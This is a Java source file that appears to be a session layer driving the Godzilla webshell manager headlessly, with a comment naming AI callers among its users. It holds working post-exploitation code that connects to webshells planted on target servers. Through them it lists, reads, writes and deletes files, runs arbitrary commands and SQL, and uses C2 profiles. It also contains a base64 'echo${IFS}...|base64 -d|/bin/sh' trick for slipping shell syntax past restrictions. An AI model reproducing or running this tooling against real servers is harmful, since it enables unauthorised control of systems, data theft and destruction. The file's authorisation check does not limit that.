package gz.bridge;

import core.ApplicationContext;
import core.imp.Cryption;
import core.imp.Payload;
import core.shell.GDatabaseResult;
import core.shell.GFile;
import core.ui.component.model.DbInfo;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/** 有状态会话层：worker 内存持有 ShellEntity / Cryption / Payload。 */
public final class SessionApi {
    private static final ConcurrentHashMap<String, Session> SESSIONS = new ConcurrentHashMap<String, Session>();
    private static final int MAX_FILE_BYTES = 2 * 1024 * 1024;
    private static final int MAX_OUTPUT_CHARS = 512 * 1024;
    // 部分目标禁止按 PATH 解析裸命令（Cannot run program "echo": error=1,
    // Operation not permitted），只有绝对路径可执行；Linux 探活优先用绝对路径回显器。
    private static final String[] PROBE_ECHO_LINUX = {
        "/bin/echo", "/usr/bin/echo", "/usr/bin/printf", "/bin/printf", "echo"
    };
    private static final String[] PROBE_ECHO_WINDOWS = {"echo"};
    private static final String[] BIN_DIRS = {
        "/usr/bin/", "/bin/", "/usr/sbin/", "/sbin/", "/usr/local/bin/"
    };

    static {
        Thread reaper = new Thread(new Runnable() {
            public void run() {
                while (true) {
                    try {
                        Thread.sleep(60L * 1000L);
                    } catch (InterruptedException e) {
                        return;
                    }
                    for (Map.Entry<String, Session> e : SESSIONS.entrySet()) {
                        Session s = e.getValue();
                        if (s.expired() && SESSIONS.remove(e.getKey(), s)) {
                            s.close();
                        }
                    }
                }
            }
        }, "gz-session-reaper");
        reaper.setDaemon(true);
        reaper.start();
    }

    private SessionApi() {}

    public static Map<String, Object> open(Map<String, Object> req) {
        RuntimeAdapter.init();
        String sessionId = Dto.str(req, "sessionId");
        String targetUrl = Dto.str(req, "targetUrl");
        String payloadName = Dto.str(req, "payload");
        String cryptionName = Dto.str(req, "cryption");
        String pass = Dto.str(req, "pass");
        String secretKey = Dto.str(req, "secretKey");

        if (sessionId.length() == 0 || targetUrl.length() == 0) {
            throw Dto.bad("sessionId 与 targetUrl 必填");
        }
        if (!Dto.bool(req, "assetIdVerified", false)) {
            throw Dto.forbidden("目标资产未经服务端校验");
        }
        if (payloadName.length() == 0 || cryptionName.length() == 0 || pass.length() == 0 || secretKey.length() == 0) {
            throw Dto.bad("payload、cryption、pass、secretKey 必填");
        }
        if (!OptionsApi.isValidCombo(payloadName, cryptionName)) {
            throw Dto.bad("cryption 不属于该 payload");
        }
        if (SESSIONS.containsKey(sessionId)) {
            throw Dto.bad("会话已存在");
        }

        Session.WorkerShell shell = new Session.WorkerShell();
        shell.setId(sessionId);
        shell.setUrl(targetUrl);
        shell.setPassword(pass);
        shell.setSecretKey(secretKey);
        shell.setPayload(payloadName);
        shell.setCryption(cryptionName);
        shell.setEncoding(Dto.str(req, "encoding").isEmpty() ? "UTF-8" : Dto.str(req, "encoding"));
        shell.setReqLeft(Dto.str(req, "reqLeft"));
        shell.setReqRight(Dto.str(req, "reqRight"));
        shell.setConnTimeout(clampTimeout(Dto.intVal(req, "connTimeout", 15000)));
        shell.setReadTimeout(clampTimeout(Dto.intVal(req, "readTimeout", 30000)));
        shell.setHeader(Dto.str(req, "headers"));
        shell.setProxyType(Dto.str(req, "proxyType"));
        shell.setProxyHost(Dto.str(req, "proxyHost"));
        shell.setProxyPort(Dto.intVal(req, "proxyPort", 0));

        String c2Yaml = Dto.str(req, "c2ProfileYaml");
        String c2Name = Dto.str(req, "c2ProfileName");
        if (OptionsApi.isC2(payloadName, cryptionName)) {
            if (c2Yaml.length() == 0) {
                if (OptionsApi.DEFAULT_C2_PROFILE.equals(c2Name)) {
                    c2Yaml = RuntimeAdapter.defaultC2ProfileYaml();
                } else if (c2Name.length() > 0) {
                    c2Yaml = ApplicationContext.getC2Profile(c2Name);
                }
                if (c2Yaml == null || c2Yaml.length() == 0) {
                    throw Dto.bad("C2 会话必须提供有效的 profile");
                }
            }
            if (c2Name.length() > 0) shell.setC2ProfileName(c2Name);
            shell.setC2ProfileYaml(c2Yaml);
        }

        // 改用 ShellEntity 标准初始化路径 initShellOpertion()：手动装配
        // （setPayloadModel + cryption.init）漏设 private 的 cryptionModel 字段，
        // 请求通道读取加密器时会 NPE、探测请求失败。标准路径按 payload/cryption
        // 字符串自建 payloadModel/cryptionModel 并完成 init，与哥斯拉 GUI 行为一致。
        try {
            Class<?> channelClass = Class.forName("shells.channel.HttpRequestChannel");
            Object request = channelClass.getConstructor(core.shell.ShellEntity.class).newInstance(shell);
            shell.setRequest((shells.channel.RequestChannel) request);
        } catch (Throwable e) {
            throw Dto.bad("请求通道初始化失败（" + diagnose(e) + "）");
        }

        boolean inited;
        try {
            inited = shell.initShellOpertion();
        } catch (Throwable e) {
            // initShellOpertion 失败分支会尝试弹 GUI 对话框，headless 下抛出 HeadlessException，
            // 掩盖了真正的握手失败原因（载荷文件损坏或凭据不匹配）。
            String diag = diagnose(e);
            if (e instanceof java.awt.HeadlessException || diag.contains("HeadlessException")) {
                throw Dto.bad("会话初始化失败：目标握手未通过（常见原因：上传的 webshell 文件被改写/损坏，"
                        + "或 pass、secret_key、payload、cryption 与文件内嵌值不一致）；"
                        + "请原样上传 godzilla_generate 返回的 artifact_path 文件后重试");
            }
            throw Dto.bad("会话初始化失败（" + diag + "）");
        }
        Cryption cryption = shell.getCryptionModule();
        Payload payload = shell.getPayloadModule();
        if (!inited || cryption == null || payload == null) {
            throw Dto.bad("会话初始化失败：加密器或载荷初始化未通过");
        }
        // initShellOpertion 内部完成 cryption.init；@PropertyAnnotation 属性在
        // 初始化后注入，请求期持续读取该字段，注入时机不影响连接。
        RuntimeAdapter.injectProperties(cryption, Dto.str(req, "suffix"));

        try {
            if (!payload.test()) throw new IllegalStateException("目标连接测试失败");
        } catch (Throwable e) {
            // 带出异常类名与有限信息帮助定位（不含请求参数/凭据）；
            // message 可能含目标 URL，压缩为单行并截断。
            throw Dto.bad("连接失败，请检查参数或目标状态（" + diagnose(e) + "）");
        }

        Session session = new Session(sessionId, payloadName, cryptionName, shell, cryption, payload);
        SESSIONS.put(sessionId, session);

        Map<String, Object> result = new LinkedHashMap<String, Object>();
        result.put("sessionId", sessionId);
        result.put("connected", Boolean.TRUE);
        result.put("payload", payloadName);
        result.put("cryption", cryptionName);
        result.put("basicsInfo", safeBasics(payload));
        return result;
    }

    public static Map<String, Object> listSessions() {
        List<Object> result = new ArrayList<Object>();
        for (Session s : SESSIONS.values()) {
            Map<String, Object> item = new LinkedHashMap<String, Object>();
            item.put("sessionId", s.id);
            item.put("payload", s.payloadName);
            item.put("cryption", s.cryptionName);
            item.put("targetUrl", s.shell.getUrl());
            result.add(item);
        }
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("sessions", result);
        return out;
    }

    public static Map<String, Object> close(String sessionId) {
        Session s = require(sessionId);
        SESSIONS.remove(sessionId);
        s.close();
        Map<String, Object> result = new LinkedHashMap<String, Object>();
        result.put("closed", Boolean.TRUE);
        return result;
    }

    public static Map<String, Object> files(String sessionId, Map<String, Object> req) {
        Session s = require(sessionId);
        String op = Dto.str(req, "op");
        if (op.length() == 0) op = "list";
        String path = Dto.str(req, "path");
        s.lock.lock();
        try {
            s.touch();
            Map<String, Object> result = new LinkedHashMap<String, Object>();
            if ("list".equals(op)) {
                List<Object> items = new ArrayList<Object>();
                // Windows 兼容：根路径返回盘符列表（对齐哥斯拉 GUI 的 Disk 树），其余路径走 getFile。
                if ((path.length() == 0 || "/".equals(path) || "\\".equals(path)) && s.payload.isWindows()) {
                    String[] roots = s.payload.listFileRoot();
                    if (roots != null) {
                        for (String root : roots) {
                            if (root == null || root.length() == 0) continue;
                            Map<String, Object> item = new LinkedHashMap<String, Object>();
                            item.put("path", root);
                            item.put("name", root);
                            item.put("isFile", Boolean.FALSE);
                            item.put("isDirectory", Boolean.TRUE);
                            item.put("size", Long.valueOf(0));
                            item.put("lastModified", "");
                            item.put("permission", "");
                            items.add(item);
                        }
                    }
                } else {
                    GFile[] files = s.payload.getFile(path.length() == 0 ? "/" : path);
                    if (files != null) {
                        for (GFile f : files) {
                            Map<String, Object> item = new LinkedHashMap<String, Object>();
                            // 部分目标端对 "."/根项不标记 isFile/isDirectory：按名称与路径形态推断为目录
                            boolean isDir = f.isDirectory();
                            boolean isFile = f.isFile();
                            if (!isDir && !isFile) {
                                String abs = f.getAbsolutePath() == null ? "" : f.getAbsolutePath();
                                String nm = f.getName() == null ? "" : f.getName();
                                isDir = abs.endsWith("/") || abs.endsWith("\\") || nm.length() == 0;
                            }
                            item.put("path", f.getAbsolutePath());
                            item.put("name", f.getName() == null ? "" : f.getName());
                            item.put("isFile", Boolean.valueOf(isFile));
                            item.put("isDirectory", Boolean.valueOf(isDir));
                            item.put("size", Long.valueOf(f.length()));
                            item.put("lastModified", f.lastModifiedStr() == null ? "" : f.lastModifiedStr());
                            item.put("permission", f.getPermission() == null ? "" : f.getPermission());
                            items.add(item);
                        }
                    }
                }
                result.put("files", items);
            } else if ("read".equals(op)) {
                byte[] data = s.payload.downloadFile(path);
                if (data == null || data.length > MAX_FILE_BYTES) throw Dto.bad("文件内容过大或不可读");
                result.put("contentBase64", Dto.encodeBase64(data));
                result.put("size", Integer.valueOf(data.length));
            } else if ("write".equals(op)) {
                byte[] data = Dto.decodeBase64(Dto.str(req, "contentBase64"));
                if (data.length > MAX_FILE_BYTES) throw Dto.bad("上传文件不得超过 2MB");
                result.put("written", Boolean.valueOf(s.payload.uploadFile(path, data)));
            } else if ("createFile".equals(op)) {
                result.put("created", Boolean.valueOf(s.payload.newFile(path)));
            } else if ("size".equals(op)) {
                result.put("size", Long.valueOf(s.payload.getFileSize(path)));
            } else if ("readChunk".equals(op)) {
                long offset = Dto.longVal(req, "offset", 0L);
                int length = Dto.intVal(req, "length", 512 * 1024);
                if (length <= 0 || length > 4 * 1024 * 1024) throw Dto.bad("length 非法（1B~4MB）");
                if (offset < 0) throw Dto.bad("offset 非法");
                byte[] data = s.payload.bigFileDownload(path, offset, length);
                result.put("contentBase64", Dto.encodeBase64(data == null ? new byte[0] : data));
                result.put("size", Integer.valueOf(data == null ? 0 : data.length));
            } else if ("writeChunk".equals(op)) {
                long offset = Dto.longVal(req, "offset", 0L);
                if (offset < 0) throw Dto.bad("offset 非法");
                byte[] data = Dto.decodeBase64(Dto.str(req, "contentBase64"));
                if (data.length == 0) throw Dto.bad("分块内容为空");
                if (data.length > 4 * 1024 * 1024) throw Dto.bad("分块不得超过 4MB");
                String ret = s.payload.bigFileUpload(path, offset, data);
                boolean ok = "ok".equals(ret);
                result.put("ok", Boolean.valueOf(ok));
                if (!ok) result.put("message", ret == null ? "" : ret);
            } else if ("delete".equals(op)) {
                result.put("deleted", Boolean.valueOf(s.payload.deleteFile(path)));
            } else if ("mkdir".equals(op)) {
                result.put("created", Boolean.valueOf(s.payload.newDir(path)));
            } else if ("move".equals(op)) {
                result.put("moved", Boolean.valueOf(s.payload.moveFile(path, Dto.str(req, "target"))));
            } else {
                throw Dto.bad("不支持的文件操作");
            }
            return result;
        } catch (Dto.GzError e) {
            throw e;
        } catch (Throwable e) {
            throw Dto.bad("文件操作失败");
        } finally {
            s.lock.unlock();
        }
    }

    /** 基础信息：对应哥斯拉 GUI 的 getInfo 页签，随时刷新。 */
    public static Map<String, Object> basics(String sessionId) {
        Session s = require(sessionId);
        s.lock.lock();
        try {
            s.touch();
            // 探活语义：目标失连时 payload 可能返回缓存的旧基础信息且不抛错，
            // safeBasics 又会把异常吞成空串，两者都会让上层把 200 误判为存活。
            // 以带 nonce 的回显往返作为连通性判据，未回显即显式报错。
            String nonce = "gzprobe" + Long.toHexString(System.nanoTime());
            String[] candidates = s.payload.isWindows() ? PROBE_ECHO_WINDOWS : PROBE_ECHO_LINUX;
            String last = "";
            for (String bin : candidates) {
                String echo;
                try {
                    echo = s.payload.execCommand(bin + " " + nonce);
                } catch (Throwable e) {
                    // 抛异常通常是链路不可达或超时，换可执行路径也不会成功，直接判定失连。
                    throw Dto.bad("目标失连（" + diagnose(e) + "）");
                }
                if (echo != null && echo.contains(nonce)) {
                    Map<String, Object> result = new LinkedHashMap<String, Object>();
                    result.put("basicsInfo", safeBasics(s.payload));
                    return result;
                }
                last = echo == null ? "" : echo;
                // 命令已真正执行但未回显 nonce（如输出被改写），换路径无意义；
                // 只有报“无法启动程序”时才尝试下一个绝对路径候选。
                if (!looksLikeExecFailure(last)) break;
            }
            String detail = summarize(last);
            throw Dto.bad("目标失连：探活回显未命中（目标可能已停止、内存马失效或禁止执行探活命令"
                    + (detail.length() == 0 ? "" : "：" + detail) + "）");
        } finally {
            s.lock.unlock();
        }
    }

    public static Map<String, Object> exec(String sessionId, Map<String, Object> req) {
        Session s = require(sessionId);
        String command = Dto.str(req, "command");
        if (command.length() == 0) throw Dto.bad("command 必填");
        s.lock.lock();
        try {
            s.touch();
            // 哥斯拉 payload 的 execCommand 只做空白切分后 Runtime.exec(argv)，
            // 不经过 shell：管道、重定向、引号、循环等语法会被当成普通参数；
            // 含 shell 语法的命令先以单 token 脚本形式交给 /bin/sh 执行。
            String output = null;
            if (!s.payload.isWindows() && needsShell(command)) {
                output = execViaShell(s, command);
            }
            if (output == null) {
                output = s.payload.execCommand(command);
                // 目标只允许绝对路径可执行文件时，裸命令会报 Cannot run program；
                // 解析为绝对路径后重试一次，保持终端/AI 调用方式不变。
                String resolved = retryWithAbsolutePath(s, command, output);
                if (resolved != null) output = resolved;
            }
            if (output != null && output.length() > MAX_OUTPUT_CHARS) {
                output = output.substring(0, MAX_OUTPUT_CHARS) + "\n[输出已截断]";
            }
            Map<String, Object> result = new LinkedHashMap<String, Object>();
            result.put("output", output == null ? "" : output);
            return result;
        } catch (Throwable e) {
            throw Dto.bad("命令执行失败");
        } finally {
            s.lock.unlock();
        }
    }

    public static Map<String, Object> sql(String sessionId, Map<String, Object> req) {
        Session s = require(sessionId);
        String sql = Dto.str(req, "sql");
        if (sql.length() == 0) throw Dto.bad("sql 必填");
        s.lock.lock();
        try {
            s.touch();
            DbInfo info = buildDbInfo(req);
            // database 字段语义：目标库名（进 currentDatabase 参与 jdbcURL 组装）
            String database = Dto.str(req, "database");
            if (database.length() > 0) info.setCurrentDatabase(database);
            // 客户端 execSql 第二参数是 execType（select/update），不可传库名；
            // 未显式指定时按语句头自动判定。
            String execType = Dto.str(req, "execType");
            if (execType.length() == 0) {
                String head = sql.trim().toLowerCase();
                boolean isQuery = head.startsWith("select") || head.startsWith("show")
                        || head.startsWith("desc") || head.startsWith("describe")
                        || head.startsWith("explain") || head.startsWith("pragma");
                execType = isQuery ? "select" : "update";
            }
            GDatabaseResult result;
            try {
                result = s.payload.execSql(info, execType, sql);
            } catch (IllegalArgumentException e) {
                // 客户端 GDatabaseResult 见 errMsg 即抛异常，而 update 类语句成功时
                // errMsg = "Query OK, N rows affected"——转为成功结果返回。
                String m = e.getMessage() == null ? "" : e.getMessage();
                if (m.startsWith("Query OK")) {
                    Map<String, Object> ok = new LinkedHashMap<String, Object>();
                    ok.put("columns", java.util.Arrays.asList("message"));
                    ok.put("rows", java.util.Arrays.asList(java.util.Arrays.asList(m)));
                    ok.put("truncated", Boolean.FALSE);
                    return ok;
                }
                throw e;
            }
            List<Object> columns = new ArrayList<Object>();
            if (result.getColumnVector() != null) columns.addAll(result.getColumnVector());
            List<Object> rows = new ArrayList<Object>();
            if (result.getRowsVector() != null) {
                for (java.util.Vector<String> row : result.getRowsVector()) {
                    List<Object> r = new ArrayList<Object>();
                    r.addAll(row);
                    rows.add(r);
                    if (rows.size() >= 1000) break;
                }
            }
            Map<String, Object> out = new LinkedHashMap<String, Object>();
            out.put("columns", columns);
            out.put("rows", rows);
            out.put("truncated", Boolean.valueOf(rows.size() >= 1000));
            return out;
        } catch (Dto.GzError e) {
            throw e;
        } catch (Throwable e) {
            String msg = e.getMessage() == null ? e.getClass().getName() : e.getMessage();
            throw Dto.bad("SQL 执行失败: " + msg);
        } finally {
            s.lock.unlock();
        }
    }

    public static Map<String, Object> plugins(String sessionId, Map<String, Object> req) {
        Session s = require(sessionId);
        String op = Dto.str(req, "op");
        if (op.length() == 0) op = "list";
        if ("list".equals(op)) {
            List<Object> items = new ArrayList<Object>();
            for (Map<String, Object> plugin : RuntimeAdapter.pluginMetadata()) {
                if (!s.payloadName.equals(plugin.get("payload"))) continue;
                Map<String, Object> item = new LinkedHashMap<String, Object>(plugin);
                item.put("enabled", Boolean.FALSE);
                items.add(item);
            }
            Map<String, Object> result = new LinkedHashMap<String, Object>();
            result.put("plugins", items);
            result.put("enabled", Boolean.FALSE);
            return result;
        }
        throw Dto.forbidden("插件未启用");
    }

    public static void closeAll() {
        for (Session s : SESSIONS.values()) {
            try {
                s.close();
            } catch (Throwable ignored) {
                // 退出阶段不向外抛出异常。
            }
        }
        SESSIONS.clear();
    }

    private static Session require(String sessionId) {
        if (sessionId == null || sessionId.length() == 0) throw Dto.bad("缺少 sessionId");
        Session s = SESSIONS.get(sessionId);
        if (s == null) throw Dto.notFound("会话不存在或已回收");
        s.touch();
        return s;
    }

    private static int clampTimeout(int value) {
        if (value < 1000) return 15000;
        if (value > 120000) return 120000;
        return value;
    }

    private static String safeBasics(Payload payload) {
        try {
            String value = payload.getBasicsInfo();
            if (value == null) return "";
            return value.length() > MAX_OUTPUT_CHARS ? value.substring(0, MAX_OUTPUT_CHARS) : value;
        } catch (Throwable e) {
            return "";
        }
    }

    private static boolean looksLikeExecFailure(String output) {
        return output != null && output.indexOf("Cannot run program") >= 0;
    }

    /** 命令是否含 shell 语法，需要交给 /bin/sh 而不是直接 Runtime.exec(argv)。 */
    private static boolean needsShell(String command) {
        String c = command.trim();
        if (c.length() == 0) return false;
        // 引号/管道/重定向/分号/变量/通配符/子 shell：payload 按空白切参时都不会生效。
        String metachars = "|&;<>$`()*?[]{}'\"\n\r";
        for (int i = 0; i < c.length(); i++) {
            if (metachars.indexOf(c.charAt(i)) >= 0) return true;
        }
        int split = 0;
        while (split < c.length() && !Character.isWhitespace(c.charAt(split))) split++;
        String head = c.substring(0, split);
        return SHELL_KEYWORDS.indexOf(" " + head + " ") >= 0;
    }

    private static final String SHELL_KEYWORDS =
            " for if while until case select do done then else elif fi esac function time ! { ";

    /**
     * 以 base64 单 token 把整条命令交给 /bin/sh -c，绕过 payload 的空白切参：
     * echo${IFS}<base64>|base64${IFS}-d|/bin/sh 在目标 sh 中展开为
     * echo <base64> | base64 -d | /bin/sh。失败时返回 null 由调用方走原路径。
     */
    private static String execViaShell(Session s, String command) {
        String encoded = java.util.Base64.getEncoder().encodeToString(
                command.getBytes(java.nio.charset.StandardCharsets.UTF_8));
        String line = "/bin/sh -c echo${IFS}" + encoded + "|base64${IFS}-d|/bin/sh";
        try {
            String out = s.payload.execCommand(line);
            if (out == null || looksLikeExecFailure(out)) return null;
            // sh 未按预期展开时通常回显原始 echo${IFS} 片段，此时退回原路径保留原始报错。
            if (out.indexOf("echo${IFS}") >= 0) return null;
            return out;
        } catch (Throwable e) {
            return null;
        }
    }

    private static String summarize(String text) {
        if (text == null) return "";
        String oneLine = text.replace('\n', ' ').replace('\r', ' ').trim();
        return oneLine.length() > 160 ? oneLine.substring(0, 160) : oneLine;
    }

    /**
     * 裸命令被目标拒绝（Cannot run program "xxx": error=1, Operation not permitted）时，
     * 先经 /usr/bin/which 解析为绝对路径重试，再按常见 bin 目录逐个尝试；
     * 返回 null 表示无需重试或全部候选失败。
     */
    private static String retryWithAbsolutePath(Session s, String command, String firstOutput) {
        if (!looksLikeExecFailure(firstOutput) || s.payload.isWindows()) return null;
        String trimmed = command.trim();
        if (trimmed.length() == 0) return null;
        int split = 0;
        while (split < trimmed.length() && !Character.isWhitespace(trimmed.charAt(split))) split++;
        String head = trimmed.substring(0, split);
        String tail = trimmed.substring(split);
        if (head.length() == 0 || head.indexOf('/') >= 0 || head.indexOf('\\') >= 0) return null;
        try {
            String which = s.payload.execCommand("/usr/bin/which " + head);
            String resolved = firstAbsolutePath(which);
            if (resolved != null) {
                String out = s.payload.execCommand(resolved + tail);
                // 解析结果不可执行时继续按目录列表尝试，避免把错误路径的报错当结果返回。
                if (!looksLikeExecFailure(out)) return out;
            }
        } catch (Throwable ignored) {
            // which 不可用或失败，继续按常见目录尝试。
        }
        for (String dir : BIN_DIRS) {
            try {
                String out = s.payload.execCommand(dir + head + tail);
                if (!looksLikeExecFailure(out)) return out;
            } catch (Throwable ignored) {
                // 该候选路径不可用，尝试下一个目录。
            }
        }
        return null;
    }

    private static String firstAbsolutePath(String output) {
        if (output == null) return null;
        for (String line : output.split("\\r?\\n")) {
            String value = line.trim();
            if (value.length() == 0) continue;
            // which 未命中时 CentOS 的 /usr/bin/which 以 $0 为前缀输出
            // "/usr/bin/which: no xxx in (...)"，按空格截断会把 "/usr/bin/which:"
            // 误判成可执行路径，进而报 Cannot run program "/usr/bin/which:"。
            // 只接受整行就是干净绝对路径的输出。
            if (value.indexOf(' ') >= 0 || value.indexOf('\t') >= 0) continue;
            if (value.indexOf(':') >= 0 || value.indexOf("Cannot run program") >= 0) continue;
            if (value.startsWith("/")) return value;
        }
        return null;
    }

    /** 失败诊断摘要：异常类名 + 单行截断 message，便于服务端定位（不含凭据）。 */
    private static String diagnose(Throwable e) {
        String msg = e.getMessage();
        String text = e.getClass().getSimpleName() + (msg == null || msg.length() == 0 ? "" : ": " + msg);
        text = text.replace('\n', ' ').replace('\r', ' ').trim();
        return text.length() > 300 ? text.substring(0, 300) : text;
    }

    @SuppressWarnings("unchecked")
    private static DbInfo buildDbInfo(Map<String, Object> req) {
        Object raw = req.get("dbInfo");
        Map<String, Object> m = raw instanceof Map ? (Map<String, Object>) raw : new LinkedHashMap<String, Object>();
        DbInfo info = new DbInfo();
        info.setConfigName(Dto.str(m, "configName"));
        info.setDatabaseType(Dto.str(m, "databaseType"));
        info.setDatabaseDrive(Dto.str(m, "databaseDrive"));
        info.setHost(Dto.str(m, "host"));
        info.setPort(Dto.intVal(m, "port", 3306));
        info.setUsername(Dto.str(m, "username"));
        info.setPassword(Dto.str(m, "password"));
        info.setDatabaseCharset(Dto.strDefault(m, "databaseCharset", "UTF-8"));
        info.setCurrentDatabase(Dto.str(m, "currentDatabase"));
        info.setConnectionString(Dto.str(m, "connectionString"));
        // 客户端 MySQL URL 模板缺少 allowPublicKeyRetrieval，MySQL 8 默认
        // caching_sha2_password 认证必失败；未显式指定连接串时补全默认 URL。
        String type = info.getDatabaseType() == null ? "" : info.getDatabaseType().toLowerCase();
        if ("mysql".equals(type) && info.getConnectionString().length() == 0) {
            StringBuilder url = new StringBuilder("jdbc:mysql://").append(info.getHost()).append(":").append(info.getPort()).append("/");
            if (info.getCurrentDatabase().length() > 0) url.append(info.getCurrentDatabase());
            url.append("?useSSL=false&allowPublicKeyRetrieval=true&serverTimezone=UTC&zeroDateTimeBehavior=convertToNull&characterEncoding=").append(info.getDatabaseCharset2().getCharsetString());
            info.setConnectionString(url.toString());
        }
        List<String> custom = Dto.strList(m, "customDatabaseList");
        info.setCustomDatabaseList(custom.toArray(new String[0]));
        return info;
    }
}
